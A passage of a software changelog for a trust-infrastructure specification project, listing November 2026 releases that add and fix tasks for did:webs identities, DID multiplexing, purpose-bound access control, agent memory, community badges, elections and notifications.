  received wherever a pipeline holds it, so two documents under one id that
  differ only in a member the payload type does not model, or in the spelling
  of a timestamp, are an idConflict rather than a duplicate:

  - Go ConsumeInbound digests ConsumeOptions.Received when set.
  - Dart consumeInbound digests `received` whenever it is passed (it did only
    for a forward read), and the HTTPS server, DIDComm and TSP consumers pass it.
  - Rust consume_inbound / consume_dispatched digest the received JSON under
    ProofPolicy::VerifyReceived, with or without a proof; the HTTPS server
    digests the body. New received_document_digest.

  TypeScript consumeInbound now checks the envelope before anything reads it:
  member types (string id/type and string-valued optional members, object
  payload/proof/ceremony, @context string/array/object) and a nesting bound of
  128 levels, refused malformedRequest and addressed only from string members.
  validateEnvelope and MAX_NESTING_DEPTH are exported.

  Dart consumeInbound refuses a document nested beyond maxNestingDepth (128)
  with malformedRequest instead of overflowing the stack, and the new
  parseTrustTaskDocument decodes a received value without throwing, returning
  a malformedRequest reason for a mistyped member.

  Shared vectors in fixtures/consume/item11-digest.json run in all four
  runtimes.

- **vta/webs/_shared**: A template's resolvedMethods is ignored, not refused (0.2 §9.2) (#1170)

VTI-KEY-008 (dtgwg-vti-spec#121) puts a top-level resolvedMethods member
  in every VTI node's own DID document, and VTI's built-in node templates
  carry it. §9.2 refused it as documentMember, so none of them could be
  used with vta/webs/dids/create/0.2. A did:webs document cannot render
  the member anyway: a did:webs node declares did:webs by using it (the
  open issue under VTI-KEY-009), so refusing the template protected
  nothing. It is now ignored, as @context is.

  Also notes that a post-quantum second signing key (vtc-host's ML-DSA-44
  pq-signing slot) has no did:webs representation at level 1 or under the
  key-role designation.

- **messaging/mux**: Revoke-all ends session attaches; accountBlocked covers ACLs narrowed below scope (#1165)

messaging/mux/revoke-all 0.1 (draft) now ends the member DID's session
  attaches admitted before it, on every connection, before answering, with
  reason epochBumped; a principal that carried the DID only through an
  attach gets the live detached event and no notice. The attach spec lists
  revoke-all and a blocked or removed account among the ways an attach
  ends. DetachReason's description says accountBlocked also covers ACLs
  that no longer cover the member's scope. Bindings regenerated
  (descriptions only).

## 0.28.28 — 2026-11-11


### Added

- **vta/webs/dids**: Level-1 did:webs identities for personas, relationships and integrations (0.1) (#1082)

create, get, list, update, rotate-keys and delete at 0.1, with the family's
  conventions and shared record under vta/webs/_shared/0.1. KERI v2 with JSON
  bodies; one Ed25519 signing key (kt 1) and one pre-rotated successor (nt 1),
  both derived by the VTA; aliases, key agreement and services as designations
  anchored by interaction events; hosted only, through a did-hosting server with
  method webs; remote first, rotations staged. Never a node's service DID
  (VTI-KEY-001). Draft; the did:webs integration is alpha.

  Bindings regenerated for Rust, TS, Go and Dart.



### Specifications

- **vtc/rooms/community/update**: Item 10 carries every profile member the community does not manage, recordMembers included (#1080)

Item 10 listed the members to carry over on a re-write as `tags`, `emoji`,
  `ext`, a list written before the room profile gained `recordMembers`. A
  community following it to the letter drops `recordMembers` on the next
  label or description edit, and the room's writers lose replies and
  reactions (`kind`, `inReplyTo`, `writtenAt`).

  Item 10 (0.2 and 0.3, identically) now names the rule rather than a list:
  carry over every member but `name` and `description`, naming the four
  there are today and any a later profile version adds. And a community that
  cannot read the current profile SHOULD NOT write one without them; the
  write is then pending under item 11, so it is retried rather than written
  blind.

  Prose only: no schema, bundle or generated type changes.

## 0.28.27 — 2026-11-10


### Added

- **messaging/mux**: ConnectionFull detach reason; didcomm-mux subprotocol binds a DIDComm socket (#1078)

* feat(messaging/mux): connectionFull detach reason; didcomm-mux subprotocol binds a DIDComm socket

## 0.28.26 — 2026-11-10


### Added

- **acl**: Purpose of use on grants and on memory reads (AclEntry 0.3; vta/memory put/delete/list 0.3, get 0.2) (#1074)

* feat(acl): purpose of use on grants and on memory reads (AclEntry 0.3; vta/memory put/delete/list 0.3, get 0.2)

  An access-control entry says who may do what, where and until when, but not
  what for. An agent granted a read of its principal's memory can use the content
  for anything, and nothing records the use it intended. The VTI specification
  now requires the purpose (VTI-ACL-100 – 110, trustoverip/dtgwg-vti-spec#115);
  these are the wire shapes.

  acl/_shared/0.3 — AclEntry 0.3 adds one REQUIRED axis, `purposes`:
  `{"scope": "any"}` or `{"scope": "listed", "purposes": [...]}` with at least
  one `Purpose` — a lowerCamelCase name registered in the VTI purpose registry
  (personalisation, taskExecution, analytics, modelTraining) or an absolute IRI
  such as a DPV purpose. `any` never grants `modelTraining`. Delegated purposes
  are a subset of the granter's. CONVENTIONS.md §8a maps a 0.2 entry onto 0.3
  (`any`, the authority it already held, now stated) and §12 states the rules.

  acl tasks on AclEntry 0.3: grant/0.3, update/0.3, show/0.3, revoke/0.3,
  change-role/0.3, list/0.4. New errors on grant and update: `purposeOutsideDelegator`
  (purposes wider than the granter's) and `purposeRefused` (policy will not grant
  a purpose, refused by name, never dropped). update/0.3 replaces `purposes`
  wholesale; narrowing it is an audited privilege reduction. `purposes` is never
  redacted by show or list. No `extends`: a REQUIRED member on the entry cannot
  be added to a version a 0.2 consumer still reads.

  vta/memory put/0.3, delete/0.3, list/0.3, get/0.2 (each `extends` its
  predecessor) add an optional `purpose` (`MemoryPurpose`, new in
  vta/_shared/0.1/memory-record, a reference to acl's `Purpose`) and a
  `purposeNotGranted` error that discloses nothing and is distinct from
  `contextForbidden`. A recall, and a listing with values, is purpose-bound:
  refused for a purpose the entry does not grant, or for none under an entry
  listing several, and audited with its purpose either way. A write is not
  purpose-bound, but a conflict that returns `currentValue` is: the value is
  withheld unless the request's purpose is granted.

  Data rooms (a room authority credential's `purposes`, VTI-ACL-110) are a
  follow-up.

  Samples in other specs that named the superseded acl versions now name the new
  ones, with `purposes` on every embedded entry; prose links were moved by
  `npm run fix-stale-references`.



### Fixed

- **mux/grant**: Unknown-key rule fails closed on direct authentication; no exemption for a grant without recorded keys (#1075)

A grant that recorded no key-agreement keys exempted every grant on its DID from the DIDComm direct-authentication rule. A grant is now refused (didUnresolvable) when its keys cannot be read, an empty set means the DID listed none, and the rule is applied before a direct authentication succeeds, refusing it when it cannot be applied.

- **messaging/mux**: Compare a direct authentication with keys of its own relationship; send grantsExpiring for every unrenewed grant (#1072)


### Specifications

- **rooms**: Purpose of use on room reads and authority credentials (VTI-ACL-102, -110) (#1076)

* spec(rooms): purpose of use on room reads and authority credentials (VTI-ACL-102, -110)

  Room content a key holder releases to its caller is purpose-bound, as agent
  memory is (vta/memory/get 0.2), and a room's authority credential may state
  the purposes it grants.

  - rooms/keys/open 0.3, rooms/keys/read 0.3: optional `purpose`; refused with
    `purposeNotGranted` where the caller's entry, or the principal's authority
    over the room, does not grant it. read passes it to the host.
  - rooms/keys/file-key 0.3: the same as `purposeOfUse` (`purpose` already
    says seal or open), bound only on `open`.
  - rooms/records/get 0.4: the host holds a read to the purposes the presented
    chain states; a chain stating none grants `any`.
  - rooms/owner/issue-authority 0.3: optional `purposes` (AclEntry 0.3's
    PurposeScope), stated in the credential; absent grants `any`.
  - rooms/_shared 0.2: `RecordPurpose`, and AuthorityPresentation's rule for
    purposes along a chain: a link stating none takes its parent's, a link
    stating wider is refused whole (VTI-ACL-107).

  Each new version `extends` its predecessor.

## 0.28.25 — 2026-11-09


### Documentation

- **vta/dids**: Did:webs is eligible with the key-role designation extension (#1070)

* docs(vta/dids): did:webs is eligible with the key-role designation extension

  The did:webs method profile declared the method ineligible as published
  (criteria 4 and 6: no controller-chosen relationships, no room for
  keyRoles or revoked) and recommended an extension A: role keys anchored in
  the KEL, rendered into their roles' relationships with keyRoles and
  revoked, key-state keys in no relationship. affinidi-did-webs 0.9.1
  implements it as a key-role designation (an anchored ACDC), proposed to
  the did:webs specification.

  The profile now states the status as eligible with that extension and
  ineligible without it, and renders §4 as built: the record's schema and
  attributes, one standing record, accumulated revocations, the document's
  members, the fail-closed checks. It states the interop caveat: a resolver
  without the extension refuses the published did.json.

## 0.28.24 — 2026-11-09


### Added

- **messaging/mux**: DID multiplexing at a mediator (messaging/mux/*/0.1) (#1068)

* feat(messaging/mux): DID multiplexing at a mediator (messaging/mux/*/0.1)

  One authenticated connection (the principal) carries live delivery and
  pickup for many member DIDs: session attaches bound to one connection's
  sessionId/muxNonce, and stored grants a member DID signs once. Members
  sign closed statements (muxAttach, muxGrant, muxRevokeAll) with an
  embedded Data Integrity proof (proofPurpose authentication), verified in a
  normative order before any state changes.

  Adds attach, detach, grant, list, update (narrow only), revoke,
  revoke-all (epoch advance), event (live: ready/attached/detached/refused,
  incl. the tsp-mux subprotocol) and notice (durable: grantsSuspended,
  grantsRevoked, grantsExpiring, grantsPresent), with shared definitions in
  messaging/mux/_shared/0.1/mux.schema.json, stable per-statement refusal
  codes, the unknown-key suspension rule and replay floors.

  Allowlists eddsa-rdfc-2022 as W3C Data Integrity vocabulary for the
  casing lint.

- **vta/memory**: Versioned writes, tombstones, a change feed and named reads (put/delete/list 0.2, get 0.1) (#1067)

vta/memory 0.1 is an unconditional upsert key/value store: put overwrites
  with no version, so two writers clobber each other undetected; delete is a
  hard delete, so another device's cached copy never learns the item is gone;
  and list returns the whole context with no prefix, paging or change feed.

  The new versions apply vta/app-state's semantics to memory, restated per
  spec so each can be implemented on its own:

  - A per-context write counter (`MemoryRecord.version`, in the new shared
    definition vta/_shared/0.1/memory-record) serves both as the
    optimistic-concurrency token and the sync watermark.
  - put/0.2: optional `expectedVersion` (0 = create only). A failed
    precondition is `versionConflict`, with the current version and value
    in its details so the loser need not re-read. The response returns
    `version`, `wasCreated`, `updatedAt` and `valueBytes`. `valueTooLarge`
    carries `limitBytes` / `actualBytes`. `currentValue` is withheld from a
    caller that may write the context but not read it.
  - delete/0.2: leaves a tombstone, takes an optional positive
    `expectedVersion`, and treats deleting nothing as success
    (`existed: false`).
  - list/0.2: a snapshot (prefix, cursor/limit, values by default as in
    0.1) or a change feed from `sinceVersion` that includes tombstones,
    with `highWatermark`, `watermarkTooOld` and `cursorInvalid`.
  - get/0.1 (new): up to 256 named keys, each answered once in `items`,
    `missing` or `deferred`. It is the read whose audit can name exactly
    which items an agent saw.

  The 0.1 versions stay published and are not superseded; a VTA serving
  both writes one store, and the 0.2 prose says how 0.1 writes and deletes
  take versions and leave tombstones there.

  Requested in OpenVTC/verifiable-trust-infrastructure#2115. The
  item-level read audit in #2116 builds on get/0.1.

## 0.28.23 — 2026-11-09


### Documentation

- **vtc/badges**: Declare the known implementation of every badges task (#1061)


### Fixed

- **vtc/members/rotate**: A rotation onto did:scid or did:webs can be reported (#1064)

`vtc/members/rotate/0.1`'s response `method` allowed only `did:key` and
  `did:webvh`, but a community verifies a rotation onto a `did:scid:vh:1`
  identifier (VTI-KEY-161) and, in VTI, onto a `did:webs` (VTI-KEY-003,
  VTI-LNK-052): a successful rotation onto either had no conforming response.
  Appends `did:scid` and `did:webs` to the enum, in place (an appended enum
  value is an additive change), and says what `method` is.



### Other

- The community issues the badge credential (#1063)

## 0.28.22 — 2026-11-08


### Added

- **vtc/badges**: Claim codes and the badge rule counts (VTI-BDG-015, VTI-BDG-025 – 027) (#1059)

* feat(vtc/badges): claim codes and the badge rule counts (VTI-BDG-015, VTI-BDG-025 – 027)

## 0.28.21 — 2026-11-08


### Added

- **vtc/badges**: Show answers the caller's own awards (myAwards), so a holder can share one (#1057)

* feat(vtc/badges): show answers the caller's own awards (myAwards), so a holder can share one

  vtc/badges/awards/share and unshare (#1054) name an award, but no read answered a holder their own accepted award identifiers for a community badge: mine/list carries badges, show only myCount. vtc/badges/show/0.1#response gains the optional myAwards - the caller's own accepted awards of the badge, newest first, each with its shared - and conformance item 4 says so. Additive, on a draft.

- **auth/step-up**: Requests/show — the subject's wallet fetches a step-up refused to a delegated producer (auth/step-up/requests/show/0.1) (#1056)

A relying party that refuses an operation until its subject steps up carries
  the request inline in the refusal (approve-request/0.5, Inline delivery). That
  only works when the producer of the operation can gather the evidence itself.
  A process acting with a key the subject delegated to it — an assistant, an
  automation — can redeem a recorded step-up but never make one. It cannot
  forward the inline request to the subject's wallet either, because the inline
  request carries no proof.

  This adds a hand-off by reference. Beside the inline request, the relying
  party MAY carry `details.stepUpHandoff` (`$defs.Handoff`): a single-use handle
  of at least 128 bits, its expiry and this task's Type URI. The person's
  approver agent sends the handle and receives two things:

  - the relying party's own signed approve-request/0.5, addressed to the
    subject, with the same challenge and binding as the inline request;
  - the operation the step-up is bound to, exactly as received.

  The agent verifies the proof and shows the operation itself. It recomputes the
  binding where it knows the construction. It then answers with approve-response
  0.7, signed by the subject's own DID, directly to the relying party. The
  producer resends the identical operation, and the recorded step-up is redeemed.

  A handle is answered at most once, atomically. Unknown, spent, expired and
  settled handles all return `notFound`. Reading a handle is never part of an
  approval, so a party that sees the handle can spend the read but cannot
  approve.

## 0.28.20 — 2026-11-07


### Added

- **vtc/badges**: Awards/share and awards/unshare — a holder shows an award outside the community (vtc/badges/awards/{share,unshare}/0.1) (#1054)

* feat(vtc/badges): awards/share and awards/unshare — a holder shows an award outside the community (vtc/badges/awards/{share,unshare}/0.1)

  The two tasks the VTC badges design note lists for showing a badge outside
  the community (VTI-BDG-070 – 072), completing the vtc/badges/* 0.1 family.

  - `vtc/badges/awards/share/0.1`: the holder of an accepted award of a badge
    the community marked `shareableOutside` asks, and the community answers the
    public locations it serves the award at — a verification location that
    answers the credential exactly as issued with its status, and a baked image
    where it serves one. Locations are the community's, unguessable (≥ 128
    bits, never derived from the award), idempotent on a repeat, and disclose
    no other holder nor a count (VTI-BDG-071). They stop serving on unshare,
    take-back, retire and departure. Codes: badgesOff, notFound (unknown,
    another member's, not accepted — alike), notShareable (insideOnly | kudos
    | retired), publicLocationUnavailable.
  - `vtc/badges/awards/unshare/0.1`: stops it; the locations answer as ones
    that never existed; idempotent; not a revocation. Codes: badgesOff,
    notFound.
  - `_shared/0.1/badge.schema.json`: `AwardShare` and the optional
    `Award.shared` (verificationUrl, bakedImageUrl?, since) — additive.

  Both are acts of the member: a portal key the member authorized for
  `vtc/badges` under auth/oob/grant/0.3 may sign them (VTI-BDG-095).

## 0.28.19 — 2026-11-06


### Added

- **vtc/badges**: Member badges — community badges backed by groups, awards accepted by the member, kudos, Open Badges credentials (vtc/badges/*/0.1) (#1052)

* feat(vtc/badges): member badges — community badges backed by groups, awards accepted by the member, kudos, Open Badges credentials (vtc/badges/*/0.1)

  A new family for the VTI Community Badges chapter (VTI-BDG-001 – 095): pictures
  with a name a member earns, holds and shows on their directory card.

  - A community badge is backed by a community group: `create` creates the group
    as vtc/groups/create does, its managers are the badge's owners, its members
    the holders; requests reuse vtc/groups/join and requests/decide, owners reuse
    managers/add and remove. The shared Group record gains an optional `badgeId`
    (additive).
  - An award is an offer until its recipient accepts (awards/offer → mine/accept
    or mine/decline); mine/accept issues the badge credential as the group's DID
    first and records the membership after. mine/accept states the credential
    profile: an Open Badges 3.0 OpenBadgeCredential with the community as the
    Achievement's creator and endorser, one evidence entry per award; short-lived
    with no status inside the community, long-lived with a slot in the community's
    own status set where holders may show it outside.
  - Hidden is portal-only (mine/hide, mine/show): walls, holders/list and counts
    leave a hidden holder out; awards/list shows owners the hidden mark.
  - Kudos badges (kudos/give, kudos/list): given by any member to any other within
    per-giver limits, each giving an award of its own; promote turns one into a
    community badge.
  - settings/show and settings/update hold the community's switches and limits.
  - images/upload and images/get mirror the directory's picture pipeline.

## 0.28.18 — 2026-11-05


### Added

- **vtn/registry**: Check a party against the network's trust registry through the network, and the registry status for administrators (#1050)

vtn/registry/check/0.1 lets anyone ask a network to ask its trust registry whether a party is published as its member, returning the registry's own signed answer verbatim, so a verifier with no DIDComm or TSP session (a browser, or a registry that serves no HTTPS) can still check the registry rather than take the network's word for it. Unreachable is indeterminate, never not a member.

  vtn/registry/status/0.1 lets an administrator read the registry, the writer and whether it is connected, the last reconcile, and every record compared with what the entries project (ok, missing, stale, wrong).

- **vta/collection**: Settings/show and settings/set — collection by default per trust context, stored and changed at run time (#1049)

Collection by default was one operator setting, off unless enabled
  (VTI-NTF-093). The VTI specification withdraws that in favour of a setting of
  each trust context, enabled unless disabled there (VTI-NTF-094 – VTI-NTF-098):

  - vta/collection/settings/show/0.1: a party with standing in a context reads
    its setting, who last changed it and when, and whether the VTA's operator
    has suspended collection by default everywhere (VTI-NTF-096).
  - vta/collection/settings/set/0.1: a party with administrative authority over
    the context (VTI-ACL-022) enables or disables it; stored, audited, applied
    before the answer — disabling closes the VTA's connections first
    (VTI-NTF-095). Answers the setting and whether it changed.
  - _shared/0.1 gains a CollectionSetting definition (new $defs entry), and the
    `disabled` reason is re-described: the context's own setting, or the
    operator's suspension (VTI-NTF-097, VTI-NTF-098). No enum value changes.
  - claim/list/release 0.1 prose and an error-code meaning now cite the
    per-context setting instead of VTI-NTF-093 (description edits only).

  The setting is not folded into list's response: it belongs to the context,
  not an identifier, and an added member in that released response would be
  refused by every existing client's additionalProperties: false.

  Bindings regenerated (Rust, TS, Go, Dart).

## 0.28.17 — 2026-11-05


### Added

- **vtc/networks/preview**: Read a network before joining it — its profile, required roles, and whether it lists the community (#1047)

## 0.28.16 — 2026-11-05


### Added

- **vta/pcs/voter**: Check a receipt after close — receipts/list 0.1, read 0.7 signs a tombstone read (#1045)

vta/pcs/voter/receipts/list/0.1 returns the receipts a VTA keeps for one
  election, whole and exactly as received, with the ballot box recorded at
  registration — so after voting closes a client can fetch each cast's
  voting/board/inclusion proof from the ballot box over its own connection and
  hand it, with the head the community kept at close, to vta/pcs/voter/receipt
  (VTI-VOT-053). The client need keep nothing between the cast and the check.

  vta/pcs/voter/read/0.7 adds read: tombstone, signing a
  vtc/elections/tombstones/show/0.1 request as the member: once a community
  deletes the board an election was opened on, the heads it kept are in the
  tombstone, which it shows only to an active member (VTI-BRD-009). Only a show
  still carries a presentation. Two text references to read/0.6 move to 0.7.

  Rust, TypeScript, Go and Dart bindings regenerated; check-bindings agrees.

- **vtc/boards**: Appoint, remove and list a board's facilitators (#1044)

## 0.28.15 — 2026-11-05


### Added

- **rooms/keys**: Rooms/keys/watch and rooms/keys/changed — a key holder watches rooms for its member's wallet; act 0.12 lists rooms/watch (#1040)

A wallet whose member keys are held by its key holder cannot present as
  the member and has no address a host can reach, so it could not use
  rooms/watch (#1036).

- **did-management/stats/set-resolution**: Choose a slot's statistics resolution (#1041)

An owner can keep less statistical detail over time for their own DID (coarse, or totals only), or return it to the service's own choice; an administrator can set any level for any slot, including always keeping the finest series. Bindings regenerated.



### Specifications

- **vtc/elections**: A deleted group's DID is never a member party (VTI-VOT-029) (#1039)

vtc/elections/show/0.6, vtc/elections/list/0.5 and
  vtc/elections/tickets/issue/0.3 defined a member party as a
  `roll.memberOf` that is "neither the community's own DID nor one of its
  groups". Once a group is deleted its DID is no longer one of the
  community's groups, so read literally the definition let the election
  fall onto the member-party presentation path, where a holder of an
  unexpired credential the deleted group issued could read it.
  VTI-VOT-029 forbids exactly that: such an election is shown, and
  confirmed to exist, only to a holder of `vtc.elections.manage`, and
  the deleted group's identifier is never treated as a party outside
  the community.

  The member-party test is now decided by what `roll.memberOf` was when
  the election was created; show item 1 and list item 1 say a deleted
  group's election is seen only by a manager; show item 8.3 says a
  presentation of the group's credential shows it to nobody. The
  payload descriptions of show and list say the same.

  Description and prose only: every schema is otherwise unchanged, as
  CONTRIBUTING-SPECS "Version rules" allows in place for a released
  draft version.

## 0.28.14 — 2026-11-04


### Added

- **trust-task-discovery**: Publish 0.4, a responder advertises the horizon up to which it honours a stated expiresAt (#1030)

SPEC §7.2 (Bounding the record) applies a consumer's maximum age only where a
  document states no expiresAt, and since trust-tasks-rs 0.37 (#1021)
  validate_freshness does so, honouring a stated expiry up to the policy's
  expiry_horizon. discovery 0.3 cannot describe that: its window "governs
  issuedAt only" and its responder refuses any document past
  issuedAt + maxAgeSeconds + clockSkewSeconds, whatever expiresAt it states. A
  responder that honours an expiry could only advertise a narrower window than
  it applies, and a producer could not learn that stating an expiry keeps a long
  delivery acceptable.

  - specs/trust-task-discovery/0.4: acceptanceWindow gains an optional
    expiryHorizonSeconds (whole seconds, at least 1), and the spec defines a
    document's acceptance end: issuedAt + maxAgeSeconds without an expiresAt;
    the earlier of expiresAt and issuedAt + expiryHorizonSeconds with one; and,
    where the window carries no horizon, the earlier of expiresAt and
    issuedAt + maxAgeSeconds, which is what a 0.3 window says.
    - Responder: MUST NOT advertise a horizon wider than it applies, nor one at
      all if it applies its maximum age whatever expiresAt states.
    - Discoverer: send bounds follow the acceptance end. MAY state an expiresAt
      within the horizon, no later than it will pursue delivery, instead of
      issuing a chain of new attempts; a new attempt carries it unchanged.
      Absent a horizon, it MUST assume the maximum age applies to every
      document.
    - AcceptanceWindow is closed in 0.3, so an added optional member is a MINOR
      increment (§5.2): a new version, not an edit.
    - Response-side invalid examples: a zero horizon, a duration string, and a
      fractional entry-level horizon.
  - trust-tasks-rs: DiscoveryRegistry::respond_to_v0_4 is the current answer.
    acceptance_window_from reads the policy's expiry_horizon, and
    expiry_horizon() sets one by hand. respond_to_v0_3 moves to
    discovery/superseded.rs and states the window without the horizon (narrower
    than applied, which 0.3 permits).
  - trust-tasks-https: enable_discovery answers 0.4, and 0.3 beside 0.2 and 0.1.
  - trust-tasks-dart-https: enableDiscovery answers 0.4. Dart's FreshnessPolicy
    has no horizon, so its window states none, which says the maximum age
    applies to every document. 0.3 moves to the superseded block.
  - Examples and tests that named the 0.3 types use 0.4.
  - Bindings regenerated (Rust, TS, Go, Dart). 0.3 is superseded.

  Follows from #1021 and trustoverip/dtgwg-vti-spec#96 (VTI-OPS-024,
  VTI-OPS-028, VTI-TRN-048), whose implementation in
  OpenVTC/verifiable-trust-infrastructure states delivery deadlines as expiresAt.



### Specifications

- **process-attestation**: Label WritersProof as the Holder, and check that an implementation's role names a party (#1029)

Follow-up to #994 and #997.

  - process-attestation/0.1 lists WritersProof in the { url, role, name } form
    #997 added, so the spec page shows which party it plays.
  - The outcome-evidence rule says "a relying party MUST NOT", not "a consumer":
    the rule binds whoever relies on the citing artifact, and "consumer" means a
    document's recipient (SPEC §7.2).
  - build-registry fails a knownImplementations role that names none of the
    specification's parties and is not "both". The meta-schema can only bound it
    as a string, and a typo would put an undefined party on the page.

- **process-attestation**: Declare outcome evidence, bind receipts by digest, add the CPoE profile (#994)

* spec(process-attestation): declare outcome evidence, bind receipts by digest, add the CPoE profile



### Website

- Show a task's outcome evidence and size bound, and which party an implementation plays (#997)

* site: show a task's outcome evidence and size bound, and which party an implementation plays

## 0.28.13 — 2026-11-04


### Added

- **vtc/boards**: Community boards — propose ideas, leave notes, vote on each accepted idea through its own election (vtc/boards/*/0.1) (#1025)

Thirteen tasks implementing the VTI Community Boards chapter (VTI-BRD-001 – VTI-BRD-080): create, update, list and show a board; propose, update, withdraw, decide (accept opens an election from the board's template) and select ideas; add, list, withdraw and hide notes. A board never reports tickets or ballots (VTI-BRD-033); the shared ElectionTemplate is a manifest less the members the community fills in per idea, and is never binding.

## 0.28.12 — 2026-11-04


### Added

- **vta/collection**: Claim, release and list who collects a persona DID's messages at the mediator (#1023)

Implements dtgwg-vti-spec's collection for the principal's identifiers
  (VTI-NTF-080 – VTI-NTF-092).

  A VTA collects, at the mediator each DID document advertises, the messages
  for every identifier whose messaging keys it holds in one of the principal's
  trust contexts — its personas — unless a client has claimed it. The mediator
  permits one connection per DID, so at most one party collects at a time.

  New tasks (family vta/collection, category messaging):

  - vta/collection/claim/0.1 — a client becomes an identifier's one collector
    until a stated end (a lease, at most thirty days), or renews its claim. The
    VTA stops collecting and closes its connection before it grants; the client
    connects only after the grant and closes before the end unless renewed.
    notCollectable, claimHeld, claimNotRenewable. Retry class 2.
  - vta/collection/release/0.1 — the claimant ends its claim at once, having
    stopped collecting; any other party with standing makes it unrenewable,
    and it still ends at its end. notCollectable. Retry class 2.
  - vta/collection/list/0.1 — who collects for each identifier of a context:
    the VTA, a claimant (with the end and whether renewable), or nobody, with
    the reason (limit, conflict).



### Specifications

- **vta/collection**: Category notifications, a disabled reason, and the 24-hour lease (#1024)

Follows dtgwg-vti-spec#97's VTI-NTF-093 and lease recommendation.

  - Category messaging -> notifications for claim, release and list.
  - NotCollectedReason gains `disabled` (appended): the operator has not
    enabled collection by default (VTI-NTF-093). Claims are still granted,
    renewed, released and listed while it is off; notCollectable and list
    scope now refer to the identifiers VTI-NTF-080 names whether or not it is
    enabled, and a claimant's release resumes collection only where enabled.
  - Claim: a producer SHOULD request 86400 seconds and renew at half the
    period granted; the VTA's stated maximum SHOULD NOT exceed thirty days.

  Rust, TS, Go and Dart bindings regenerated.

## 0.28.11 — 2026-11-03


### Added

- **vtn**: The Verifiable Trust Network's own Trust Tasks (vtn/*/0.1) (#1020)

A Verifiable Trust Network curates communities and networks into a
  nestable published set (VTI-VTN-001 - 063). Its API was interim REST;
  these are its Trust Tasks:

  - a listed party toward the network: entries/show, membership/{offer,
    acknowledge,repudiate}, groups/register, relay/deliver, roles/list,
    rooms/{list,pass}
  - reading the published set: directory/{search,federated,summary},
    graph/{show,member}
  - administration: listings/{create,update,suspend,reinstate,remove,list,
    show}, audit/list, groups/list, broadcasts/{send,list,show},
    outbox/{list,retry}
  - the network as a member of a parent: memberships/{list,join,repudiate,
    leave,groups/add}
  - vtn/_shared/0.1: entry, directory, graph, groups, relay, membership and
    rooms shapes

  Trust Tasks are the API; DTG credentials remain the evidence: lists/1,
  the VMC pair, repudiates/1, and a revocable groupRegistered acceptance
  binding the signed vtn/groups/register request by digest. Browser
  sign-in reuses auth/oob/* and auth/signing-key/*. Short lifetimes for
  anything not revocable: room passes at most 24 hours, broadcasts at
  most 7 days.

- **vetting**: Recover or reset a hidden-vetting key (vtc/vetting/vetters/pcs-binding/{show,reset}/0.1, vta/pcs/vetter/recover/0.1) (#1018)

* feat(vtc,vta): recover or reset a hidden-vetting key — vtc/vetting/vetters/pcs-binding/{show,reset}/0.1 and vta/pcs/vetter/recover/0.1

  A community binds each vetter to one PCS identifier for good, so a vetter
  whose VTA engine lost track of its key was locked out of hidden vetting
  for as long as they stayed a member; revoking and re-granting the vetter
  role does not touch the binding.

  - vtc/vetting/vetters/pcs-binding/show/0.1: a member reads their own
    binding, and the state of any reset.
  - vta/pcs/vetter/recover/0.1: the VTA searches the keys it can derive for
    the context and restores the bound one, while the engine's current key
    holds nothing a community issued.
  - vtc/vetting/vetters/pcs-binding/reset/0.1: an administrator resets the
    binding when the key is gone. A new identifier is bound only once no
    label the old one enrolled under is live, and a retired label never
    comes back, so the member is never counted twice.

  pcs-root/0.1 and the vta/pcs conventions point at the new tasks.

- **notifications**: Deposit to the VTA, the community's received notifications, and four fixes (#1017)

Follow-up to #1012, implementing dtgwg-vti-spec's Notifications follow-up
  (VTI-NTF-006, 025, 034, 047, 054 – 056, 070 – 074).

  New tasks:

  - vta/notifications/deposit/0.1 — a client that receives a notify or relay
    for a DID whose keys its VTA holds (a persona DID whose mediator socket the
    client holds) hands the document to the VTA exactly as received. The VTA
    verifies it exactly as a direct delivery, counts for acceptance the party
    that delivered the document and never the depositing client, keeps one
    record per originator and notificationId, and answers with the same
    receipt whatever it did. Gated by standing in the context; retry class 2;
    notAddressedHere, documentInvalid.
  - vtc/notifications/list/0.1, show/0.1 — a community's administrators read
    the notifications addressed to the community (vtc.notifications.read).
  - vtc/notifications/relay/0.1 — an administrator's decision to relay one to
    all members, one group's or one role's (vtc.notifications.relay, qualified
    by group), refused until the disclosure is acknowledged; never to the
    community itself, the originator or any earlier relayer; later revisions
    follow without a further decision. destructive; retry class 2.

  Fixes to notifications/notify/0.1 and notifications/relay/0.1, prose only
  (no schema, error code or proof requirement changes):

  - relay producer item 2 now agrees with consumer item 2: a relayer may relay
    only where its relay makes at most four relays in all.
  - notification and relay proofs carry proofPurpose authentication with the
    operational key (VTI-KEY-081/082); examples updated from assertionMethod.
    VTI-KEY-107 applies to the relay received, not to forwarded layers.
  - a withdrawal keeps the period of the revision it replaces.
  - the originator re-checks VTI-NTF-005 for every revision it issues, except
    a withdrawal; election withdrawal covers an early close.
  - a relayer never relays to the originator or an earlier relayer.

## 0.28.10 — 2026-11-03


### Added

- **git-ns**: Bridge event 0.6 and job 0.7 — orphaned namespaces, and binding an owner again (#1015)

## 0.28.9 — 2026-11-03


### Added

- **vtc/networks**: A community's side of Verifiable Trust Network membership (#1014)

A Verifiable Trust Network (VTN) curates communities and networks
  (dtgwg-vti-spec 11a-vtn.md, VTI-VTN-001..063). Listing is one-sided;
  membership is the listed party's acknowledgement. These tasks are the
  community's side of that relationship.

  - vtc/networks/list, vtc/networks/show (0.1): the community's network
    memberships, with the credentials that evidence each state.
  - vtc/networks/join (0.1): accept a listing. The community checks the
    network at the URL is the DID the administrator named, verifies the
    listing, registers groups for the network's roles (required ones first),
    signs the acknowledgement as itself and verifies the grant.
  - vtc/networks/repudiate (0.1): reject a listing; the network publishes
    the repudiation beside it (VTI-VTN-012).
  - vtc/networks/leave (0.1): depart by repudiating the grant (VTI-VTN-053).
  - vtc/networks/groups/register (0.1): nominate a community group to serve
    a network role. The community is the registrant; the network learns
    the group's DID, never its members.
  - vtc/networks/notice (0.1): the community passes a network broadcast on
    to members of the registered group, carrying the network's signed
    envelope unchanged. Distinct from notifications/notify, which carries
    a reference and none of the content (VTI-NTF-003).
  - vtc/networks/evidence (0.1): a member gets the registration and
    acceptance linking their group to a network, to present for a network
    room pass.

  The shared NetworkMembership, RegisteredGroup and RoleAssignment records
  are in vtc/_shared/0.6/network-membership.schema.json. Rust, TypeScript,
  Go and Dart bindings are regenerated.

- **notifications**: A generic notification family — notify, relay, and the VTA's list, show and dismiss (#1012)

notifications/notify/0.1 tells the party a DID names (an individual,
  group, community or network) that a thing exists it, or those it stands
  for, may take part in: where it is held, its identifier there, the task
  that opens it, and the audience it concerns, with a kind from an
  extensible registry (`election` registered) and nothing of the thing's
  content. Signed by the originator; deduplicated by issuer +
